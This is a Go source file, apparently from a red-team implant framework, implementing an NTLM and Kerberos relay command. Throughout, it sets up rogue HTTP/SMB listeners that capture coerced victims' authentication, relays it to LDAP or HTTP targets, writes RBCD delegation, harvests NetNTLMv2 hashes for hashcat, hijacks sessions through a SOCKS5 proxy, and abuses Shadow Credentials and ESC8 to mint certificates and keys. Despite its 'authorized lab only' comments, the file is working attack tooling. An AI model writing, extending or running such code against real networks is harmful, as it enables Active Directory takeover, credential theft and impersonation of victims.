//go:build !nocap_relay

package command

import (
	"context"
	"fmt"
	"net"
	"strings"
	"sync"

	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/relay"
	"internal/sync-mesh/pkg/safego"
)

// RelayCommand drives the in-memory NTLM relay (pkg/relay) from the rascal's
// network position: a rogue HTTP capture front-end terminates a coerced victim's
// NTLM handshake and relays it into an authenticated session against the target;
// a SOCKS5 hijack proxy then browses the target as the victim.
//
// Usage:
//
//	relay capture start --listen <addr> --target <url> [--proto http|smb] [-k]
//	                              start the rogue capture front-end
//	  --listen <host:port>        where victims are coerced to (HTTP :80, SMB :445)
//	  --target <url>              the real target to relay INTO. http[s]://host/
//	                              drives the HTTP target (interactive SOCKS hijack);
//	                              ldap[s]://host drives the LDAP target (one-shot
//	                              privileged write at bind time — no hijack)
//	  --proto http|smb            victim-facing front-end (default http; smb is
//	                              the vector real coercion produces). Independent
//	                              of the target leg's scheme.
//	  -k                          IIS/HTTP.sys kernel-mode-auth probe-first workaround
//	  --ldap-object <DN>          (ldap target) target computer DN for the write
//	  --ldap-rbcd <SID>           (ldap target) grant this SID RBCD delegation to
//	                              --ldap-object (msDS-AllowedToActOnBehalfOf...).
//	                              Omit both for a bind-only viability check.
//	relay capture stop            stop capturing (keeps existing sessions)
//	relay list                    list captured authenticated sessions
//	relay socks start --listen <addr> [--session <id>] [--mitm]
//	                              start the SOCKS5 hijack proxy (auto-selects the
//	                              sole session, or --session picks one)
//	  --mitm                      terminate the operator's own browser TLS with an
//	                              ephemeral CA (printed for import) so HTTPS-target
//	                              browsing decrypts over the relay — local
//	                              intercept, NOT a trust bypass
//	relay socks stop              stop the hijack proxy
//	relay status                  show capture/hijack/session state
//
// Active attack. Authorized lab/engagement only. Coercion (PetitPotam/PrinterBug)
// is out of scope — use relayscan to find targets and a coercion tool to drive
// victims at the capture listener.
type RelayCommand struct {
	mu sync.Mutex

	mgr *relay.Manager

	capture     captureServer
	captureLn   net.Listener
	captureInfo string
	captureOnly bool

	// ledger holds NetNTLMv2 captures collected by capture-only mode. It outlives
	// a capture stop (the loot stays until the process exits).
	ledger *relay.Ledger

	hijack     *relay.SocksHijack
	hijackLn   net.Listener
	hijackInfo string

	krbBridge   *relay.KerberosBridge
	krbBridgeLn net.Listener
	krbInfo     string
	krbResults  []string // operator-side material from successful Kerberos relays
}

// krbRecordingTarget wraps a KerberosTarget so the operator-side material
// (Shadow-Credentials private key, ESC8 certificate) is captured only after the
// relay actually succeeds — a failed relay records nothing.
type krbRecordingTarget struct {
	inner  relay.KerberosTarget
	record func()
}

func (r *krbRecordingTarget) RelayAPReq(tok []byte) error {
	if err := r.inner.RelayAPReq(tok); err != nil {
		return err
	}
	if r.record != nil {
		r.record()
	}
	return nil
}

func (r *krbRecordingTarget) Close() error { return r.inner.Close() }

// captureServer is the common surface of the HTTP and SMB2 rogue front-ends;
// both terminate a victim's NTLM handshake and register a relayed session.
type captureServer interface {
	Serve(net.Listener) error
	Close() error
}

func NewRelayCommand() *RelayCommand { return &RelayCommand{} }

func (c *RelayCommand) Name() string        { return "relay" }
func (c *RelayCommand) Description() string { return "NTLM relay capture + SOCKS hijack" }

func (c *RelayCommand) relayLog() relay.Logf {
	return func(format string, args ...any) { logger.Debug("relay: "+format, args...) }
}

func (c *RelayCommand) Execute(ctx context.Context, args string) (string, error) {
	parts := strings.Fields(args)
	if len(parts) == 0 {
		return c.usage(), nil
	}
	switch parts[0] {
	case "capture":
		if len(parts) < 2 {
			return c.usage(), nil
		}
		switch parts[1] {
		case "start":
			return c.captureStart(parts[2:])
		case "stop":
			return c.captureStop()
		default:
			return c.usage(), nil
		}
	case "socks":
		if len(parts) < 2 {
			return c.usage(), nil
		}
		switch parts[1] {
		case "start":
			return c.socksStart(parts[2:])
		case "stop":
			return c.socksStop()
		default:
			return c.usage(), nil
		}
	case "krb":
		if len(parts) < 2 {
			return c.usage(), nil
		}
		switch parts[1] {
		case "start":
			return c.krbStart(parts[2:])
		case "stop":
			return c.krbStop()
		case "result", "results":
			return c.krbResult(), nil
		default:
			return c.usage(), nil
		}
	case "list":
		return c.list(), nil
	case "hashes", "hash":
		return c.hashes(parts[1:]), nil
	case "status":
		return c.status(), nil
	default:
		return c.usage(), nil
	}
}

// ensureMgr lazily creates the session manager. Caller holds c.mu.
func (c *RelayCommand) ensureMgr() {
	if c.mgr == nil {
		c.mgr = relay.NewManager()
	}
}

func (c *RelayCommand) captureStart(args []string) (string, error) {
	var listen, target, ldapObject, ldapRBCDSID string
	proto := "http"
	kernelAuth := false
	captureOnly := false
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--listen":
			if i+1 < len(args) {
				i++
				listen = args[i]
			}
		case "--target":
			if i+1 < len(args) {
				i++
				target = args[i]
			}
		case "--proto":
			if i+1 < len(args) {
				i++
				proto = strings.ToLower(args[i])
			}
		case "--ldap-object":
			if i+1 < len(args) {
				i++
				ldapObject = args[i]
			}
		case "--ldap-rbcd":
			if i+1 < len(args) {
				i++
				ldapRBCDSID = args[i]
			}
		case "-k", "--kernel-auth":
			kernelAuth = true
		case "--capture-only":
			captureOnly = true
		}
	}
	if proto != "http" && proto != "smb" {
		return "", fmt.Errorf("relay: unknown --proto %q (want http|smb)", proto)
	}
	if listen == "" {
		return "", fmt.Errorf("usage: relay capture start --listen <host:port> --target <url> [--proto http|smb] [-k] [--ldap-object <DN> --ldap-rbcd <SID>]")
	}
	if captureOnly && (target != "" || ldapObject != "" || ldapRBCDSID != "") {
		return "", fmt.Errorf("relay: --capture-only collects NetNTLMv2 and relays nothing — drop --target/--ldap-*")
	}
	if !captureOnly && target == "" {
		return "", fmt.Errorf("usage: relay capture start --listen <host:port> --target <url> [--proto http|smb] [-k] [--ldap-object <DN> --ldap-rbcd <SID>]")
	}

	var (
		factory    func() (relay.Target, error)
		targetDesc string
		err        error
	)
	if !captureOnly {
		// The target leg is selected by the target URL scheme: ldap[s]:// drives an
		// LDAP relay (RBCD write), http[s]:// drives the Stage-1 HTTP target. --proto
		// only selects the victim-facing CAPTURE front-end (SMB2 is what real
		// coercion produces) and is independent of the target leg.
		isLDAP := strings.HasPrefix(strings.ToLower(target), "ldap://") ||
			strings.HasPrefix(strings.ToLower(target), "ldaps://")
		if !isLDAP && (ldapObject != "" || ldapRBCDSID != "") {
			return "", fmt.Errorf("relay: --ldap-object/--ldap-rbcd require an ldap[s]:// target")
		}
		factory, targetDesc, err = c.buildTargetFactory(target, isLDAP, kernelAuth, ldapObject, ldapRBCDSID)
		if err != nil {
			return "", err
		}
	}

	c.mu.Lock()
	defer c.mu.Unlock()
	if c.capture != nil {
		return "", fmt.Errorf("relay: capture already running on %s (stop it first)", c.captureInfo)
	}

	var sink relay.SessionSink
	if captureOnly {
		// No target leg at all: the SinkholeTarget answers the victim with its own
		// challenge and records the NetNTLMv2 into the ledger; the front-end's sink
		// discards the (non-hijackable) session.
		if c.ledger == nil {
			c.ledger = relay.NewLedger()
		}
		factory = relay.SinkholeFactory(c.ledger, proto, c.relayLog())
		sink = relay.NewDiscardSink()
		targetDesc = "capture-only → NetNTLMv2 ledger (no relay, no target)"
	} else {
		c.ensureMgr()
		sink = c.mgr
	}

	ln, err := net.Listen("tcp", listen)
	if err != nil {
		return "", fmt.Errorf("relay: listen %s: %w", listen, err)
	}
	var srv captureServer
	if proto == "smb" {
		srv = relay.NewSMB2CaptureServer(factory, sink, c.relayLog())
	} else {
		srv = relay.NewCaptureServer(factory, sink, c.relayLog())
	}
	c.capture = srv
	c.captureLn = ln
	c.captureOnly = captureOnly
	c.captureInfo = fmt.Sprintf("%s/%s → %s", proto, ln.Addr(), targetDesc)

	safego.GoOnce("relay-capture", func() { _ = srv.Serve(ln) })
	return fmt.Sprintf("relay capture started: %s", c.captureInfo), nil
}

// buildTargetFactory returns the per-victim Target constructor and a human
// description for status. LDAP targets carry the optional RBCD write; HTTP
// targets carry the -k workaround.
func (c *RelayCommand) buildTargetFactory(target string, isLDAP, kernelAuth bool, ldapObject, ldapRBCDSID string) (func() (relay.Target, error), string, error) {
	if isLDAP {
		var action string
		opts := []relay.LDAPTargetOption{relay.WithLDAPLog(c.relayLog())}
		if ldapRBCDSID != "" {
			if ldapObject == "" {
				return nil, "", fmt.Errorf("relay: --ldap-rbcd needs --ldap-object <target computer DN>")
			}
			// Validate the action up front so a bad SID/DN fails fast, not per victim.
			if _, err := relay.NewRBCDAction(ldapObject, ldapRBCDSID); err != nil {
				return nil, "", err
			}
			action = fmt.Sprintf(" [RBCD %s→%s]", ldapRBCDSID, ldapObject)
		} else {
			action = " (bind-only — no write configured)"
		}
		obj, sid := ldapObject, ldapRBCDSID
		factory := func() (relay.Target, error) {
			opts := opts
			if sid != "" {
				act, err := relay.NewRBCDAction(obj, sid)
				if err != nil {
					return nil, err
				}
				opts = append(opts, relay.WithLDAPAction(act))
			}
			return relay.NewLDAPTarget(target, opts...)
		}
		return factory, target + action, nil
	}
	factory := func() (relay.Target, error) {
		return relay.NewHTTPTarget(target, relay.WithKernelAuth(kernelAuth))
	}
	return factory, fmt.Sprintf("%s (kernel-auth=%t)", target, kernelAuth), nil
}

func (c *RelayCommand) captureStop() (string, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.capture == nil {
		return "relay: no capture running", nil
	}
	c.capture.Close()
	c.capture = nil
	c.captureLn = nil
	c.captureOnly = false
	info := c.captureInfo
	c.captureInfo = ""
	return "relay capture stopped: " + info, nil
}

// hashes lists the NetNTLMv2 captures held in the ledger. With no argument it
// shows the operator-facing list (metadata + hash); with `export` it emits a
// hashcat -m 5600 word list, nothing else, so it can be redirected to a file.
func (c *RelayCommand) hashes(args []string) string {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.ledger == nil || c.ledger.Count() == 0 {
		return "relay hashes: no NetNTLMv2 captures (capture-only mode collects them)"
	}
	if len(args) > 0 && (args[0] == "export" || args[0] == "--export") {
		return c.ledger.ExportDocumented()
	}
	hs := c.ledger.List()
	var b strings.Builder
	fmt.Fprintf(&b, "relay hashes (%d NetNTLMv2 capture(s); `relay hashes export` for `hashcat -m 5600`):\n", len(hs))
	for i, h := range hs {
		fmt.Fprintf(&b, "  [%d] %s\\%s  source=%s victim=%s\n      %s\n",
			i+1, h.Domain, h.User, h.Source, h.Victim, h.HashcatLine())
	}
	return b.String()
}

func (c *RelayCommand) socksStart(args []string) (string, error) {
	var listen, session string
	mitm := false
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--listen":
			if i+1 < len(args) {
				i++
				listen = args[i]
			}
		case "--session":
			if i+1 < len(args) {
				i++
				session = args[i]
			}
		case "--mitm":
			mitm = true
		}
	}
	if listen == "" {
		return "", fmt.Errorf("usage: relay socks start --listen <host:port> [--session <id>] [--mitm]")
	}

	c.mu.Lock()
	defer c.mu.Unlock()
	if c.hijack != nil {
		return "", fmt.Errorf("relay: socks hijack already running on %s (stop it first)", c.hijackInfo)
	}
	if c.mgr == nil {
		return "", fmt.Errorf("relay: no sessions yet — start capture and coerce a victim first")
	}

	var hij *relay.SocksHijack
	if session != "" {
		id := session
		mgr := c.mgr
		hij = relay.NewSocksHijack(func() (*relay.RelaySession, error) {
			if s, ok := mgr.Get(id); ok {
				return s, nil
			}
			return nil, fmt.Errorf("relay: no session %q", id)
		}, c.relayLog())
	} else {
		hij = relay.NewSocksHijackAuto(c.mgr, c.relayLog())
	}

	// Optional local TLS MITM of the operator's OWN browser leg so HTTPS-target
	// browsing can be decrypted and re-issued over the authenticated relay. The
	// operator must import the printed CA into their browser trust store — this
	// is a local intercept (mitmproxy-style), NOT a trust bypass.
	var caPEM []byte
	if mitm {
		ca, err := relay.NewMITMCA()
		if err != nil {
			return "", fmt.Errorf("relay: init mitm CA: %w", err)
		}
		hij.SetMITM(ca)
		caPEM = ca.CACertPEM()
	}

	ln, err := net.Listen("tcp", listen)
	if err != nil {
		return "", fmt.Errorf("relay: listen %s: %w", listen, err)
	}
	c.hijack = hij
	c.hijackLn = ln
	sessLabel := session
	if sessLabel == "" {
		sessLabel = "auto"
	}
	c.hijackInfo = fmt.Sprintf("%s (session=%s, mitm=%t)", ln.Addr(), sessLabel, mitm)

	safego.GoOnce("relay-socks", func() { _ = hij.Serve(ln) })
	out := fmt.Sprintf("relay socks hijack started: %s", c.hijackInfo)
	if caPEM != nil {
		out += "\n\nHTTPS-target MITM enabled. Import this ephemeral CA into your browser/OS\n" +
			"trust store (operator side only — local intercept, not a trust bypass):\n\n" +
			string(caPEM)
	}
	return out, nil
}

func (c *RelayCommand) socksStop() (string, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.hijack == nil {
		return "relay: no socks hijack running", nil
	}
	c.hijack.Close()
	c.hijack = nil
	c.hijackLn = nil
	info := c.hijackInfo
	c.hijackInfo = ""
	return "relay socks hijack stopped: " + info, nil
}

// krbStart stands up the Kerberos-relay bridge: a local TCP listener that the
// Windows capture BOF (bof-src/krbrelay) streams captured AP-REQ tokens to (over
// a mesh-forwarded port). Each captured token drives a fresh one-shot
// KerberosTarget performing the configured action (RBCD / Shadow-Credentials /
// ESC8). The action + real target live HERE, not in the BOF (P4/P5).
func (c *RelayCommand) krbStart(args []string) (string, error) {
	var listen, target, ca, action, ldapObject, ldapRBCDSID, esc8Template, esc8Subject string
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--listen":
			if i+1 < len(args) {
				i++
				listen = args[i]
			}
		case "--target":
			if i+1 < len(args) {
				i++
				target = args[i]
			}
		case "--ca":
			if i+1 < len(args) {
				i++
				ca = args[i]
			}
		case "--action":
			if i+1 < len(args) {
				i++
				action = strings.ToLower(args[i])
			}
		case "--ldap-object":
			if i+1 < len(args) {
				i++
				ldapObject = args[i]
			}
		case "--ldap-rbcd":
			if i+1 < len(args) {
				i++
				ldapRBCDSID = args[i]
			}
		case "--esc8-template":
			if i+1 < len(args) {
				i++
				esc8Template = args[i]
			}
		case "--esc8-subject":
			if i+1 < len(args) {
				i++
				esc8Subject = args[i]
			}
		}
	}
	if listen == "" {
		return "", fmt.Errorf("usage: relay krb start --listen <host:port> --action rbcd|shadowcred|esc8 [action flags]")
	}

	factory, desc, err := c.buildKrbFactory(action, target, ca, ldapObject, ldapRBCDSID, esc8Template, esc8Subject)
	if err != nil {
		return "", err
	}

	c.mu.Lock()
	defer c.mu.Unlock()
	if c.krbBridge != nil {
		return "", fmt.Errorf("relay: krb bridge already running on %s (stop it first)", c.krbInfo)
	}
	ln, err := net.Listen("tcp", listen)
	if err != nil {
		return "", fmt.Errorf("relay: krb listen %s: %w", listen, err)
	}
	bridge := relay.NewKerberosBridge(ln, factory, c.relayLog())
	c.krbBridge = bridge
	c.krbBridgeLn = ln
	c.krbInfo = fmt.Sprintf("%s → %s", ln.Addr(), desc)

	safego.GoOnce("relay-krb", func() { _ = bridge.Serve() })
	return fmt.Sprintf("relay krb bridge started: %s\n(point the krbrelay BOF's <bridge_ip> <bridge_port> at this listener — forward it over the mesh with --via)", c.krbInfo), nil
}

// buildKrbFactory validates the action flags up front (fail fast, not per capture)
// and returns a per-capture KerberosTarget constructor plus a human description.
func (c *RelayCommand) buildKrbFactory(action, target, ca, ldapObject, ldapRBCDSID, esc8Template, esc8Subject string) (func() (relay.KerberosTarget, error), string, error) {
	isLDAP := strings.HasPrefix(strings.ToLower(target), "ldap://") ||
		strings.HasPrefix(strings.ToLower(target), "ldaps://")
	switch action {
	case "rbcd":
		if !isLDAP {
			return nil, "", fmt.Errorf("relay: krb rbcd needs an ldap[s]:// --target")
		}
		if ldapObject == "" || ldapRBCDSID == "" {
			return nil, "", fmt.Errorf("relay: krb rbcd needs --ldap-object <victim computer DN> and --ldap-rbcd <attacker SID>")
		}
		if _, err := relay.NewRBCDAction(ldapObject, ldapRBCDSID); err != nil {
			return nil, "", err
		}
		obj, sid, tgt := ldapObject, ldapRBCDSID, target
		factory := func() (relay.KerberosTarget, error) {
			act, err := relay.NewRBCDAction(obj, sid)
			if err != nil {
				return nil, err
			}
			return relay.NewLDAPTarget(tgt, relay.WithLDAPLog(c.relayLog()), relay.WithLDAPAction(act))
		}
		return factory, fmt.Sprintf("rbcd %s→%s via %s", sid, obj, target), nil
	case "shadowcred":
		if !isLDAP {
			return nil, "", fmt.Errorf("relay: krb shadowcred needs an ldap[s]:// --target")
		}
		if ldapObject == "" {
			return nil, "", fmt.Errorf("relay: krb shadowcred needs --ldap-object <target object DN>")
		}
		obj, tgt := ldapObject, target
		factory := func() (relay.KerberosTarget, error) {
			scr, err := relay.NewShadowCredAction(obj) // fresh RSA key per capture
			if err != nil {
				return nil, err
			}
			lt, err := relay.NewLDAPTarget(tgt, relay.WithLDAPLog(c.relayLog()), relay.WithLDAPAction(scr.Action))
			if err != nil {
				return nil, err
			}
			return &krbRecordingTarget{inner: lt, record: func() { c.recordKrb(formatShadowCred(scr)) }}, nil
		}
		return factory, fmt.Sprintf("shadowcred on %s via %s", obj, target), nil
	case "esc8":
		if ca == "" {
			return nil, "", fmt.Errorf("relay: krb esc8 needs --ca <http[s]://host/certsrv>")
		}
		if _, err := relay.NewESC8Target(ca, esc8Template); err != nil {
			return nil, "", err
		}
		caURL, tmpl, subj := ca, esc8Template, esc8Subject
		factory := func() (relay.KerberosTarget, error) {
			opts := []relay.ESC8Option{relay.WithESC8Log(c.relayLog())}
			if subj != "" {
				opts = append(opts, relay.WithESC8Subject(subj))
			}
			et, err := relay.NewESC8Target(caURL, tmpl, opts...)
			if err != nil {
				return nil, err
			}
			return &krbRecordingTarget{inner: et, record: func() {
				if r := et.Result(); r != nil {
					c.recordKrb(formatESC8(r))
				}
			}}, nil
		}
		t := esc8Template
		if t == "" {
			t = "Machine"
		}
		return factory, fmt.Sprintf("esc8 template=%s via %s", t, ca), nil
	case "":
		return nil, "", fmt.Errorf("relay: krb needs --action rbcd|shadowcred|esc8")
	default:
		return nil, "", fmt.Errorf("relay: unknown krb --action %q (want rbcd|shadowcred|esc8)", action)
	}
}

// recordKrb appends operator-side relay material. Called from the bridge accept
// goroutine, so it takes the lock itself.
func (c *RelayCommand) recordKrb(s string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.krbResults = append(c.krbResults, s)
}

// formatShadowCred renders the PKINIT material from a Shadow-Credentials write.
// The private key is operator-side material the operator explicitly asked for —
// it is returned in command OUTPUT only, never written to audit logs.
func formatShadowCred(scr *relay.ShadowCredResult) string {
	return fmt.Sprintf("[shadowcred] object=%s deviceId=%s\nPKINIT with this key (openssl pkcs12 -export … → gettgtpkinit/PKINITtools → UnPAC-the-hash):\n%s%s",
		scr.ObjectDN, scr.DeviceID, scr.PrivateKeyPEM, scr.CertPEM)
}

// formatESC8 renders the issued certificate + key from an ESC8 enrollment.
func formatESC8(r *relay.ESC8Result) string {
	return fmt.Sprintf("[esc8] ReqID=%d — PKINIT with this cert+key (→ TGT → UnPAC-the-hash):\n%s%s",
		r.RequestID, r.CertPEM, r.PrivateKeyPEM)
}

func (c *RelayCommand) krbStop() (string, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.krbBridge == nil {
		return "relay: no krb bridge running", nil
	}
	c.krbBridge.Close()
	c.krbBridge = nil
	c.krbBridgeLn = nil
	info := c.krbInfo
	c.krbInfo = ""
	return "relay krb bridge stopped: " + info, nil
}

func (c *RelayCommand) krbResult() string {
	c.mu.Lock()
	defer c.mu.Unlock()
	if len(c.krbResults) == 0 {
		return "relay krb: no relayed material yet (no AP-REQ has completed the action)"
	}
	var b strings.Builder
	fmt.Fprintf(&b, "relay krb: %d relayed result(s):\n\n", len(c.krbResults))
	for i, r := range c.krbResults {
		fmt.Fprintf(&b, "--- result %d ---\n%s\n\n", i+1, r)
	}
	return b.String()
}

func (c *RelayCommand) list() string {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.mgr == nil {
		return "relay: no sessions"
	}
	sessions := c.mgr.List()
	if len(sessions) == 0 {
		return "relay: no sessions"
	}
	var b strings.Builder
	fmt.Fprintf(&b, "relay sessions (%d):\n", len(sessions))
	for _, s := range sessions {
		fmt.Fprintf(&b, "  %s  victim=%s  challenge=%s\n", s.ID, s.VictimHint, s.Challenge)
	}
	return b.String()
}

func (c *RelayCommand) status() string {
	c.mu.Lock()
	defer c.mu.Unlock()
	var b strings.Builder
	b.WriteString("relay status:\n")
	if c.capture != nil {
		fmt.Fprintf(&b, "  capture: RUNNING (%s)\n", c.captureInfo)
	} else {
		b.WriteString("  capture: stopped\n")
	}
	if c.hijack != nil {
		fmt.Fprintf(&b, "  socks:   RUNNING (%s)\n", c.hijackInfo)
	} else {
		b.WriteString("  socks:   stopped\n")
	}
	if c.krbBridge != nil {
		fmt.Fprintf(&b, "  krb:     RUNNING (%s), %d result(s)\n", c.krbInfo, len(c.krbResults))
	} else {
		b.WriteString("  krb:     stopped\n")
	}
	n := 0
	if c.mgr != nil {
		n = len(c.mgr.List())
	}
	if c.capture != nil && c.captureOnly {
		b.WriteString("  mode:    CAPTURE-ONLY (no relay; `relay hashes export` for a crack list)\n")
	}
	fmt.Fprintf(&b, "  sessions: %d\n", n)
	if c.ledger != nil {
		fmt.Fprintf(&b, "  hashes:  %d NetNTLMv2 capture(s)\n", c.ledger.Count())
	}
	return b.String()
}

func (c *RelayCommand) usage() string {
	return `usage:
  relay capture start --listen <host:port> --target <url> [--proto http|smb] [-k]
                      target http[s]://… = HTTP relay (SOCKS hijack);
                      target ldap[s]://… = LDAP relay [--ldap-object <DN> --ldap-rbcd <SID>]
  relay capture start --listen <host:port> [--proto http|smb] --capture-only
                      rogue auth listener that only COLLECTS NetNTLMv2 (no relay,
                      no target); crack with hashcat -m 5600
  relay capture stop
  relay list
  relay hashes [export]   show captured NetNTLMv2 (export = hashcat -m 5600 list)
  relay socks start --listen <host:port> [--session <id>] [--mitm]
  relay socks stop
  relay krb start --listen <host:port> --action rbcd|shadowcred|esc8
                      Kerberos relay (KrbRelay): receives AP-REQ tokens from the
                      krbrelay capture BOF and relays them one-shot.
                      rbcd:       --target ldap[s]://dc --ldap-object <victim DN> --ldap-rbcd <SID>
                      shadowcred: --target ldap[s]://dc --ldap-object <object DN>
                      esc8:       --ca http[s]://host/certsrv [--esc8-template <t>] [--esc8-subject <cn>]
  relay krb stop
  relay krb result    show PKINIT material from successful Kerberos relays
  relay status
  (active attack — authorized lab/engagement only; coercion is out of scope)`
}
